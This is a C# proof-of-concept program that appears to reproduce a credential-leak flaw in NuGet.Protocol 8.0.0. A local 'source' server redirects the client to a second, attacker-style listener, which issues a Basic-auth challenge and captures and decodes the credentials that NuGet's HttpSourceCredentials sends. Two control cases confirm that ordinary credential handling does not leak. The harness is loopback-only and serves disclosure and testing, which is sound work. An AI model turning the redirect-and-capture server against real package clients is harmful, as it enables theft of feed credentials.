using System.Net;
using System.Net.Sockets;
using System.Text;
using NuGet.Configuration;
using NuGet.Protocol;

internal static class Program
{
    private const string User = "proof-user";
    private const string Password = "proof-password";

    private static async Task<int> Main()
    {
        Console.WriteLine("NuGet.Protocol 8.0.0 cross-origin redirect credential test");
        Console.WriteLine("Source: http://127.0.0.1:<port>/redirect");
        Console.WriteLine("Redirect target: http://127.0.0.2:<port>/capture");
        Console.WriteLine();

        var nugetResult = await RunScenario("NuGet HttpSourceCredentials", _ => CreateNuGetCredentials());
        var rawResult = await RunScenario("Raw NetworkCredential control", _ => new NetworkCredential(User, Password));
        var scopedResult = await RunScenario("URI-scoped CredentialCache control", CreateScopedCredentialCache);

        Console.WriteLine();
        Console.WriteLine($"NUGET_WRAPPER_SENT_CREDENTIALS={nugetResult.CredentialsCaptured}");
        Console.WriteLine($"RAW_NETWORK_CREDENTIAL_SENT_CREDENTIALS={rawResult.CredentialsCaptured}");
        Console.WriteLine($"SCOPED_CREDENTIAL_CACHE_SENT_CREDENTIALS={scopedResult.CredentialsCaptured}");

        if (!nugetResult.CredentialsCaptured ||
            rawResult.CredentialsCaptured ||
            scopedResult.CredentialsCaptured)
        {
            Console.Error.WriteLine("RESULT=UNEXPECTED");
            return 1;
        }

        Console.WriteLine("RESULT=REPRODUCED");
        return 0;
    }

    private static ICredentials CreateNuGetCredentials()
    {
        // Exact public NuGet configuration path:
        // PackageSourceCredential.ToICredentials() returns AuthTypeFilteredCredentials
        // wrapping a NetworkCredential. HttpSourceCredentials then delegates GetCredential
        // for every requested URI while inheriting from CredentialCache.
        var sourceCredential = new PackageSourceCredential(
            source: "trusted-feed",
            username: User,
            passwordText: Password,
            isPasswordClearText: true,
            validAuthenticationTypesText: null);

        return new HttpSourceCredentials(sourceCredential.ToICredentials());
    }

    private static ICredentials CreateScopedCredentialCache(Uri sourceUri)
    {
        var cache = new CredentialCache();
        cache.Add(sourceUri, "Basic", new NetworkCredential(User, Password));
        return cache;
    }

    private static async Task<ScenarioResult> RunScenario(
        string name,
        Func<Uri, ICredentials> credentialFactory)
    {
        using var sourceListener = new TcpListener(IPAddress.Any, 0);
        using var attackerListener = new TcpListener(IPAddress.Any, 0);
        sourceListener.Start();
        attackerListener.Start();

        int sourcePort = ((IPEndPoint)sourceListener.LocalEndpoint).Port;
        int attackerPort = ((IPEndPoint)attackerListener.LocalEndpoint).Port;

        var sourceUri = new Uri($"http://127.0.0.1:{sourcePort}/redirect");
        var attackerUri = new Uri($"http://127.0.0.2:{attackerPort}/capture");

        using var captureTimeout = new CancellationTokenSource(TimeSpan.FromSeconds(4));
        Task sourceTask = ServeRedirectAsync(sourceListener, attackerUri);
        Task<string?> captureTask = CaptureBasicCredentialsAsync(attackerListener, captureTimeout.Token);

        using var handler = new HttpClientHandler
        {
            AllowAutoRedirect = true,
            UseProxy = false,
            PreAuthenticate = false,
            Credentials = credentialFactory(sourceUri)
        };

        using var client = new HttpClient(handler)
        {
            Timeout = TimeSpan.FromSeconds(8)
        };

        using HttpResponseMessage response = await client.GetAsync(sourceUri);
        await sourceTask;

        string? authorization = null;
        try
        {
            authorization = await captureTask;
        }
        catch (OperationCanceledException)
        {
            // Expected for controls where the redirected host cannot obtain credentials.
        }

        string? decoded = TryDecodeBasicAuthorization(authorization);

        Console.WriteLine($"[{name}] final_status={(int)response.StatusCode} {response.StatusCode}");
        Console.WriteLine($"[{name}] attacker_authorization={(authorization is null ? "<none>" : authorization)}");
        Console.WriteLine($"[{name}] decoded_credentials={(decoded is null ? "<none>" : decoded)}");

        return new ScenarioResult(authorization is not null, decoded);
    }

    private static async Task ServeRedirectAsync(TcpListener listener, Uri target)
    {
        using TcpClient client = await listener.AcceptTcpClientAsync();
        using NetworkStream stream = client.GetStream();
        _ = await ReadHeadersAsync(stream, CancellationToken.None);

        string response =
            "HTTP/1.1 302 Found\r\n" +
            $"Location: {target.AbsoluteUri}\r\n" +
            "Content-Length: 0\r\n" +
            "Connection: close\r\n\r\n";

        await WriteAsync(stream, response, CancellationToken.None);
    }

    private static async Task<string?> CaptureBasicCredentialsAsync(
        TcpListener listener,
        CancellationToken cancellationToken)
    {
        // First request should be unauthenticated. A 401 challenge then asks the client
        // to authenticate to the redirected (attacker-controlled) origin.
        for (int attempt = 0; attempt < 3; attempt++)
        {
            using TcpClient client = await listener.AcceptTcpClientAsync(cancellationToken);
            using NetworkStream stream = client.GetStream();
            string headers = await ReadHeadersAsync(stream, cancellationToken);

            string? authorization = headers
                .Split("\r\n", StringSplitOptions.RemoveEmptyEntries)
                .FirstOrDefault(line => line.StartsWith("Authorization:", StringComparison.OrdinalIgnoreCase));

            if (authorization is not null)
            {
                await WriteAsync(
                    stream,
                    "HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                    cancellationToken);

                return authorization["Authorization:".Length..].Trim();
            }

            await WriteAsync(
                stream,
                "HTTP/1.1 401 Unauthorized\r\n" +
                "WWW-Authenticate: Basic realm=\"redirect-proof\"\r\n" +
                "Content-Length: 0\r\n" +
                "Connection: close\r\n\r\n",
                cancellationToken);
        }

        return null;
    }

    private static async Task<string> ReadHeadersAsync(
        NetworkStream stream,
        CancellationToken cancellationToken)
    {
        var bytes = new List<byte>();
        var oneByte = new byte[1];

        while (true)
        {
            int count = await stream.ReadAsync(oneByte.AsMemory(), cancellationToken);
            if (count == 0)
            {
                break;
            }

            bytes.Add(oneByte[0]);
            int length = bytes.Count;

            if (length >= 4 &&
                bytes[length - 4] == 13 &&
                bytes[length - 3] == 10 &&
                bytes[length - 2] == 13 &&
                bytes[length - 1] == 10)
            {
                break;
            }
        }

        return Encoding.ASCII.GetString(bytes.ToArray());
    }

    private static async Task WriteAsync(
        NetworkStream stream,
        string response,
        CancellationToken cancellationToken)
    {
        byte[] bytes = Encoding.ASCII.GetBytes(response);
        await stream.WriteAsync(bytes.AsMemory(), cancellationToken);
        await stream.FlushAsync(cancellationToken);
    }

    private static string? TryDecodeBasicAuthorization(string? authorization)
    {
        if (authorization is null ||
            !authorization.StartsWith("Basic ", StringComparison.OrdinalIgnoreCase))
        {
            return null;
        }

        try
        {
            return Encoding.UTF8.GetString(Convert.FromBase64String(authorization[6..]));
        }
        catch (FormatException)
        {
            return "<invalid-basic-token>";
        }
    }

    private sealed record ScenarioResult(bool CredentialsCaptured, string? DecodedCredentials);
}
